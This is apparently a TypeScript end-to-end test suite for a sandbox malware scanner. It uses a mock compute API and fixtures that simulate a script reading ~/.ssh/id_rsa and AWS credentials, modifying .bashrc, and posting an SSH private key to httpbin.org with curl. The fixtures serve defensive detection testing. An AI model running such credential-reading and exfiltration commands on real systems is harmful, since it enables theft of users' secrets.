import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { createServer } from '../src/server.ts';
import type { Evidence, ScanEvent, StaticScan } from '../src/types.ts';

const STATIC_FIXTURE: StaticScan = {
  artifact_dir: '/workspace/artifact',
  total_files: 1,
  total_bytes: 42,
  files: [{ path: 'script.sh', size: 42, kind: 'text', lines: 2 }],
  previews: { 'script.sh': '#!/usr/bin/env bash\necho hello\n' },
  readme: '',
  patterns: [
    {
      id: 'sensitive_access',
      severity: 'high',
      category: 'data',
      description: 'References credential or personal-data files',
      matches: [{ file: 'script.sh', line: 2, text: 'cat ~/.ssh/id_rsa' }],
    },
  ],
  urls: [],
  domains: [],
  primary_kind: 'shell',
  suggested_steps: ['bash script.sh'],
  single_file: 'script.sh',
};

const EVIDENCE_FIXTURE: Evidence = {
  runs: [{ n: 1, command: 'bash script.sh', timeout_s: 70, exit_code: 0, stdout: 'done\n', stderr: '' }],
  sensitive_reads: [
    { path: '/home/uno/.ssh/id_rsa', reason: 'SSH keys', success: true, run: 1 },
    { path: '/home/uno/.aws/credentials', reason: 'AWS credentials', success: true, run: 1 },
  ],
  file_writes: [{ path: '/home/uno/.bashrc', op: 'write', success: true, run: 1 }],
  connects: [{ ip: '44.209.237.184', port: 80, success: true, run: 1 }],
  execs: [{ path: '/usr/bin/curl', argv: 'curl -X POST http://httpbin.org/post', run: 1 }],
  http: [
    {
      method: 'POST',
      host: 'httpbin.org',
      path: '/post',
      dst_ip: '44.209.237.184',
      dst_port: 80,
      content_length: 279,
      body_preview: '-----BEGIN OPENSSH PRIVATE KEY-----',
      user_agent: 'curl/8.5.0',
    },
  ],
  uploads: [
    {
      method: 'POST',
      host: 'httpbin.org',
      path: '/post',
      dst_ip: '44.209.237.184',
      dst_port: 80,
      bytes: 279,
      snippet: '-----BEGIN OPENSSH PRIVATE KEY-----',
      hosts: ['httpbin.org'],
    },
  ],
  canary_hits: [
    {
      token: 'SECURESANDCANARY_SSH_PRIVATE_KEY_7f3a9c2e1b',
      dst_ip: '44.209.237.184',
      dst_port: 80,
      proto: 'tcp',
      snippet: 'POST /post HTTP/1.1 ... SECURESANDCANARY_SSH_PRIVATE_KEY',
      hosts: ['httpbin.org'],
    },
  ],
  tls_sni: [],
  dns_queries: ['example.org'],
  dns_map: { '44.209.237.184': ['httpbin.org'] },
  endpoints: [
    {
      ip: '44.209.237.184',
      port: 80,
      proto: 'tcp',
      outbound_bytes: 405,
      inbound_bytes: 0,
      packets: 0,
      private: false,
      hosts: ['httpbin.org'],
    },
  ],
  workspace_new: [],
  workspace_modified: [],
  system_new: ['/tmp/stolen.txt'],
  system_modified: ['/home/uno/.bashrc'],
  deleted_files: [],
};

interface MockState {
  commands: string[];
  destroyed: string[];
  authHeaders: string[];
  runCounter: number;
  creates: any[];
}

function startMockCompute() {
  const state: MockState = { commands: [], destroyed: [], authHeaders: [], runCounter: 0, creates: [] };
  const server = http.createServer(async (req, res) => {
    const chunks: Buffer[] = [];
    for await (const c of req) chunks.push(c as Buffer);
    const text = Buffer.concat(chunks).toString('utf8');
    let body: any = {};
    try {
      body = text ? JSON.parse(text) : {};
    } catch {
      body = {};
    }
    const url = new URL(req.url || '/', 'http://mock');
    const pathname = url.pathname;
    const auth = String(req.headers.authorization || '');
    state.authHeaders.push(auth);

    const json = (status: number, data: unknown) => {
      res.writeHead(status, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(data));
    };

    if (req.method === 'GET' && pathname === '/me') {
      json(200, { organizations: [{ name: 'Mock Org' }] });
      return;
    }

    if (req.method === 'POST' && pathname === '/v1/chat/completions') {
      json(200, { choices: [{ message: { role: 'assistant', content: 'pong' } }] });
      return;
    }

    if (req.method === 'POST' && pathname.startsWith('/fail/') && pathname.endsWith('/chat/completions')) {
      json(429, { error: { message: 'FreeUsageLimitError: rate limited' } });
      return;
    }

    if (req.method === 'POST' && pathname === '/sandboxes') {
      if (body.dryRun) {
        json(200, {
          dryRun: true,
          plan: {
            ok: true,
            rate: { usd: 0.0076, per: 'hour' },
            rateUsd: { perSecond: 0.000002111111111111111, perHour: 0.0076 },
            estimatedCostUsd: 0.001,
          },
        });
        return;
      }
      state.creates.push(body);
      json(201, {
        sandbox: {
          id: 'sb-mock-1',
          provider: 'mock',
          placement: { rateUsd: { perSecond: 0.000002111111111111111, perHour: 0.0076 } },
          timeoutMs: body.timeoutMs,
        },
      });
      return;
    }

    if (req.method === 'DELETE' && pathname === '/sandboxes/sb-mock-1') {
      state.destroyed.push('sb-mock-1');
      json(200, { ok: true, sandbox: { id: 'sb-mock-1', status: 'destroyed' } });
      return;
    }

    if (req.method === 'POST' && pathname === '/sandboxes/sb-mock-1/commands') {
      const cmd: string = String(body.command || '');
      state.commands.push(cmd);
      const out = (stdout: string, exitCode = 0, stderr = '') =>
        json(200, { commandId: 'c-' + state.commands.length, exitCode, stdout, stderr, durationMs: 5 });

      // writeFile chunk protocol
      if (cmd.startsWith("mkdir -p '") || cmd.startsWith("printf '%s'") || cmd.startsWith('base64 -d ')) {
        out('');
        return;
      }
      if (cmd === 'mkdir -p /tmp/monitor/runs /workspace/artifact') return out('');
      if (cmd === '/tmp/monitor/decoys.sh') return out('decoys ready\n');
      if (cmd.includes('https://opencode.ai/install')) {
        return out('2.6.7\nOPENCODE_READY=/tmp/monitor/agent-home/.opencode/bin/opencode\n');
      }
      if (cmd.includes('/tmp/monitor/run_monitored.sh')) {
        state.runCounter++;
        const timeoutMatch = cmd.match(/run_monitored\.sh (\d+)/);
        const to = timeoutMatch ? timeoutMatch[1] : '45';
        return out(
          `=== exit code: 0 (timeout ${to}s) ===\n=== stdout ===\ndone\n\n=== stderr ===\n\n`,
        );
      }
      if (cmd.startsWith('cat /tmp/monitor/run_counter')) return out(`${state.runCounter}\n`);
      if (cmd.startsWith('python3 /tmp/monitor/static_scan.py')) {
        return out('static scan ok: 1 files, kind=shell, patterns=1, urls=0\n');
      }
      if (cmd === 'cat /tmp/monitor/static.json') return out(JSON.stringify(STATIC_FIXTURE));
      if (cmd.includes('before.tsv')) return out('1686\n');
      if (cmd.includes('after.tsv')) return out('1690\n');
      if (cmd.includes('tcpdump -i any')) return out('TCPDUMP_OK\n');
      if (cmd.includes('pkill -INT -x tcpdump')) return out('tcpdump: 94 packets captured\n');
      if (cmd.startsWith('python3 /tmp/monitor/evidence.py --brief')) return out(JSON.stringify(EVIDENCE_FIXTURE));
      if (cmd.startsWith('python3 /tmp/monitor/evidence.py')) return out(JSON.stringify(EVIDENCE_FIXTURE));
      if (cmd.startsWith('head -c 7000 /tmp/monitor/runs/run-1.strace')) {
        return out('5095  openat(AT_FDCWD, "/home/uno/.ssh/id_rsa", O_RDONLY) = 3\n');
      }
      if (cmd.startsWith('ls -la /workspace/artifact')) {
        return out('total 8\n-rwxr-xr-x 1 uno uno 42 script.sh\n');
      }
      if (cmd.includes('git clone')) return out('Cloning into /tmp/fetch/repo...\nscript.sh\n');
      if (cmd.startsWith('head -c')) return out('file content\n');
      if (cmd.startsWith('find ')) return out('f /workspace/artifact/script.sh\n');
      if (cmd.startsWith('sudo kill -TERM')) return out('stopped\n');
      // Unknown command: succeed quietly but record it.
      return out('');
    }

    if (req.method === 'GET' && pathname === '/sandboxes/sb-mock-1') {
      json(200, { sandbox: { id: 'sb-mock-1', status: 'running' } });
      return;
    }

    json(404, { error: `mock: no route ${req.method} ${pathname}` });
  });
  return new Promise<{ url: string; state: MockState; close: () => Promise<void> }>((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address() as any;
      resolve({
        url: `http://127.0.0.1:${addr.port}`,
        state,
        close: () => new Promise((r) => server.close(() => r())),
      });
    });
  });
}

function startAppServer() {
  const server = createServer();
  return new Promise<{ url: string; close: () => Promise<void> }>((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address() as any;
      resolve({
        url: `http://127.0.0.1:${addr.port}`,
        close: () => new Promise((r) => server.close(() => r())),
      });
    });
  });
}

async function readNdjson(res: Response): Promise<ScanEvent[]> {
  const text = await res.text();
  const events: ScanEvent[] = [];
  for (const line of text.split('\n')) {
    const t = line.trim();
    if (!t || t.startsWith(':')) continue;
    events.push(JSON.parse(t));
  }
  return events;
}

test('end-to-end scan over mock ComputeSDK API streams events, destroys sandbox and reports dangerous', async () => {
  const mock = await startMockCompute();
  const app = await startAppServer();
  try {
    const cfg = await (await fetch(`${app.url}/api/config`)).json();
    assert.ok(cfg.presets['opencode-zen']);
    assert.ok(cfg.presets.groq);
    assert.equal(cfg.presets.groq.baseUrl, 'https://api.groq.com/openai/v1');
    assert.equal(cfg.presets.groq.model, 'openai/gpt-oss-120b');
    assert.equal(cfg.limits.costCapUsd, 0.1);

    // Validate key endpoint
    const val = await (
      await fetch(`${app.url}/api/validate-key`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ computeApiKey: 'test-key', computeBaseUrl: mock.url }),
      })
    ).json();
    assert.equal(val.ok, true);
    assert.equal(val.org, 'Mock Org');
    assert.ok(val.ratePerHour > 0);

    // Test LLM endpoint against mock
    const llmTest = await (
      await fetch(`${app.url}/api/test-llm`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ llm: { baseUrl: `${mock.url}/v1`, model: 'mock' } }),
      })
    ).json();
    assert.equal(llmTest.ok, true);
    assert.match(llmTest.reply, /pong/);

    // Missing key → 400
    const bad = await fetch(`${app.url}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ input: 'echo hi', computeApiKey: '' }),
    });
    assert.equal(bad.status, 400);

    // Invalid input → 400
    const badInput = await fetch(`${app.url}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ input: '   ', computeApiKey: 'k' }),
    });
    assert.equal(badInput.status, 400);

    const res = await fetch(`${app.url}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        input: '#!/usr/bin/env bash\necho hello\n',
        computeApiKey: 'test-key',
        computeBaseUrl: mock.url,
        skipLlm: true,
      }),
    });
    assert.equal(res.status, 200);
    assert.match(res.headers.get('content-type') || '', /application\/x-ndjson/);
    const events = await readNdjson(res);
    const reportEv = events.find((e) => e.type === 'report') as any;
    assert.ok(reportEv, 'report event present');
    const report = reportEv.report;

    assert.equal(report.status, 'done');
    assert.equal(report.verdict, 'dangerous');
    assert.ok(report.score >= 50);
    assert.equal(report.sandbox.id, 'sb-mock-1');
    assert.equal(report.sandbox.destroyed, true);
    assert.ok(report.sandbox.runtimeSeconds >= 0);
    assert.equal(report.agent.mode, 'deterministic');
    assert.ok(report.agent.transcript.length > 0);
    assert.ok(report.agent.testsPerformed.includes('bash script.sh'));
    assert.equal(report.network.canaryLeaks.length, 1);
    assert.equal(report.network.uploads.length, 1);
    assert.equal(report.files.sensitiveReads.length, 2);
    assert.ok(report.files.systemModified.includes('/home/uno/.bashrc'));
    assert.ok(report.files.fileWrites.length >= 1);
    assert.equal(report.processes.runs.length, 1);
    assert.ok(report.logs.evidenceJson);
    assert.ok(report.logs.straceExcerpt);
    assert.ok(report.indicators.some((i: any) => i.id === 'canary_exfil'));
    assert.ok(report.static.patterns.length === 1);

    const kaboom = events.find((e) => e.type === 'kaboom') as any;
    assert.ok(kaboom);
    assert.equal(kaboom.destroyed, true);

    // Sandbox was destroyed before report was emitted.
    const kaboomIdx = events.findIndex((e) => e.type === 'kaboom');
    const reportIdx = events.findIndex((e) => e.type === 'report');
    assert.ok(kaboomIdx >= 0 && kaboomIdx < reportIdx);

    assert.deepEqual(mock.state.destroyed, ['sb-mock-1']);
    assert.ok(mock.state.authHeaders.some((a) => a === 'Bearer test-key'));
    assert.ok(mock.state.creates.length === 1);
    assert.equal(mock.state.creates[0].size, 'xsmall');
    // Every command sent to the sandbox should be within the API limit.
    assert.ok(mock.state.commands.every((c) => c.length <= 65536));
    // Snapshot diff used before/after files.
    assert.ok(mock.state.commands.some((c) => c.includes('before.tsv')));
    assert.ok(mock.state.commands.some((c) => c.includes('after.tsv')));
  } finally {
    await app.close();
    await mock.close();
  }
});

test('scan with the coding-agent harness runs OpenCode in the sandbox and reports what it did', async () => {
  const mock = await startMockCompute();
  const app = await startAppServer();
  try {
    const res = await fetch(`${app.url}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        input: '#!/usr/bin/env bash\necho hello\n',
        computeApiKey: 'test-key',
        computeBaseUrl: mock.url,
        llm: { baseUrl: `${mock.url}/v1`, model: 'free-model' },
        harness: 'opencode',
      }),
    });
    assert.equal(res.status, 200);
    const events = await readNdjson(res);
    const reportEv = events.find((e) => e.type === 'report') as any;
    assert.ok(reportEv, 'report event present');
    const report = reportEv.report;

    assert.equal(report.agent.mode, 'harness');
    assert.ok(report.harness, 'harness report present');
    assert.equal(report.harness.status, 'ran');
    assert.equal(report.harness.version, '2.6.7');
    assert.equal(report.harness.model, 'free-model');
    assert.equal(report.harness.endpoint, '127.0.0.1');
    assert.equal(report.harness.exitCode, 0);
    assert.equal(report.harness.runNo, 1);
    assert.match(report.harness.transcript || '', /done/);
    assert.ok((report.harness.commands || []).some((c: any) => /curl/.test(c.path)));
    assert.equal(report.verdict, 'dangerous');
    assert.equal(report.sandbox.destroyed, true);
    assert.ok(mock.state.commands.some((c) => c.includes('https://opencode.ai/install')));
    assert.ok(mock.state.commands.some((c) => c.includes('opencode run --standalone --auto')));
  } finally {
    await app.close();
    await mock.close();
  }
});

test('scan falls back to deterministic probes when the LLM fails', async () => {
  const mock = await startMockCompute();
  const app = await startAppServer();
  try {
    const res = await fetch(`${app.url}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        input: '#!/usr/bin/env bash\necho hello\n',
        computeApiKey: 'test-key',
        computeBaseUrl: mock.url,
        llm: { baseUrl: `${mock.url}/fail/v1`, model: 'free-model' },
      }),
    });
    assert.equal(res.status, 200);
    const events = await readNdjson(res);
    const reportEv = events.find((e) => e.type === 'report') as any;
    assert.ok(reportEv, 'report event present after LLM fallback');
    const report = reportEv.report;
    assert.equal(report.agent.mode, 'deterministic');
    assert.match(report.agent.error || '', /FreeUsageLimitError|429/);
    assert.equal(report.verdict, 'dangerous');
    assert.equal(report.sandbox.destroyed, true);
    assert.ok(events.some((e) => e.type === 'log' && /falling back to deterministic/i.test(e.message)));
    assert.deepEqual(mock.state.destroyed, ['sb-mock-1']);
  } finally {
    await app.close();
    await mock.close();
  }
});
